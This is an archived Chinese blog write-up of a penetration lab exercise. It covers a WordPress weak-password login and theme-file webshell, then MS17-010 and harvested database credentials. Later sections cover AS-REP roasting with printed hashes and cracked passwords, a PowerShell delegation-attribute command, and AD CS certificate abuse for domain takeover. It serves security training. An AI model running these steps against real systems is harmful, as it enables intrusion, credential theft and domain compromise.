---
title: 渗透记录：春秋云镜 2022网鼎杯半决赛复盘
author: nvme0n1p
blog_name: 溴化锂的笔记本
blog_url: https://nvme0n1p.dev/
source_url: https://nvme0n1p.dev/posts/pentesting-wdb-semi-final
published_at: '2025-04-12'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
- 题解
summary: 一天一个靶场…慢慢玩吧
license: 版权归原作者所有
content_hash: sha256:5e9f8459d8ebc31c6a1573144f654dc2c4c994d3f39006123072571642654c83
---

> **原文标题**：渗透记录：春秋云镜 2022网鼎杯半决赛复盘
> **作者 / 博客**：nvme0n1p（[溴化锂的笔记本](https://nvme0n1p.dev/)）
> **原文链接**：<https://nvme0n1p.dev/posts/pentesting-wdb-semi-final>
> **发布日期**：2025-04-12 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

> ☝

> 用时：2h 30min？

### 入口机

两个端口，22显然不能用。（嗯看了下那个cve也不能打）

看看80

![](./images/01.webp)

是wordpress。弱密码登录后台（ admin/123456 ）改主题。

我这里改的是twentytwentytwo的index.php

改完之后直接连antsword

拿到flag1

![](./images/02.webp)

然后传stowaway上去，加个代理。然后继续扫

```bash
172.22.15.13 XR-DC01
172.22.15.18 80 XR-CA ADCS
172.22.15.24 80,3306 XR-WIN08 MS17-010
172.22.15.26 本机
172.22.15.35 XR-0687
```

### ms17_010

似乎是最简单的…？

![](./images/03.webp)

连上，flag2拿下。

看了下有`phpMyAdmin`，能找到密码。root/root@#123

登上去，翻到了最喜欢的用户名列表。。

![](./images/04.webp)

导出一下，并且导出用户名

```python
import re
lines = open("zdoosys_user.sql","r").readlines()
for line in lines:
    match = re.search(r'(\w+)@xiaorang.lab',line)
    if match:
        print(match.group(1))
```

跑一下有没有AS-REP Roasting

![](./images/05.webp)

```
[email protected]:d67bd3cdb8f8263a2b627c568e9dec95$4a7891e13a5767dd0d3b3a2db1428e47471bb8d5784b2f60a90fe7cfbd87dcc10a3b86b46fa5f3917879e57934ea8a49f9fbeb2fa44c3b523fb407cf94a438c798d6bcbf6aefbed2b926f50be66e22a4f4ebaebdedc7c0ab36ad56dd1fe57e7e8f4691f0892c24b7bef19970cd2857d0c2bd4d89e084d0f5c0e785942e7d49f4c9cc2d428272833b3334b1c599844d19c32ee788bac5cfb44c1e0f06c42dbd837295a1629d3bfe4e499e8e7aca06c2a6b65a1d5ae36289bb3fb72953a5578a49b39075b15261bde6ff7a1cc4e38be5243e0aab38491b54e9114d95127acbf42d5ac4ec21ee5a230c8fc66b42
[email protected]:934e6eca67a8e8959262f942a5183a70$cb92da4c4f6c2ce03212b1ad706601cc23fe1d014debb6ad292662f6b178e8359c1519f26816c6941035994b86dbb600f3b99be8afd7ddc7f62c3f00af739ce772f6e6e6276d526aa6a0d694fcf6f777d18bbe32ef60e6ba57730db822a23f35be18f813868fb7421fef9677c17582746eb6bb5d072952ca7fed18b6f1be52d484b420223c7290ed28fbcef54909ee90d18024c5bc2239d9ef21dc7b5bb0a506b972a8315d51473d79ac5a63eb051ebcbdb710d228047570cfa14c53db390ae29e49552b3ca10621f12f8fa5acd1fa6495dcb1630fddcd0a45dbcb5573df17744a51ec083f3571358eb18806

```

hashcat爆破一下。

```bash
lixiuying:winniethepooh
huachunmei:1qaz2wsx
```

rdp连上去，也可以传个session。使用powerview.ps1，查看机器id

![](./images/06.webp)

修改服务资源msDS-AllowedToActOnBehalfOfOtherIdentity属性

```powershell
$SD = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;S-1-5-21-3745972894-1678056601-2622918667-1147)";$SDBytes = New-Object byte[] ($SD.BinaryLength);$SD.GetBinaryForm($SDBytes, 0);Get-DomainComputer XR-0687 | Set-DomainObject -Set @{'msds-allowedtoactonbehalfofotheridentity'=$SDBytes} -Verbose
```

创建票据，

![](./images/07.webp)

连接：（这里要改一下host，不然连不上）

![](./images/08.webp)

剩下有个dc和一个ca，和Magic Relay是一样的，

> ☝

> 这是一个 Active Directory 域权限提升漏洞，通过滥用 Active Directory 证书服务 （AD CS） 来请求具有任意攻击者控制的 DNS 主机名的计算机证书，这可以使域中的任何计算机帐户模拟域控制器，从而实现完全的域接管。

添加账户

![](./images/09.webp)

生成证书

![](./images/10.webp)

分离

```powershell
openssl pkcs12 -in xr-dc01.pfx -nodes -out test.pem                                     6s Py base ☕ 1.8 06:14:17 下午
openssl rsa -in test.pem -out test.key
openssl x509 -in test.pem -out test.crt
```

使用passthecert生成凭据并登录

![](./images/11.webp)

![](./images/12.webp)

![](./images/13.webp)

![](./images/14.webp)

![](./images/15.webp)
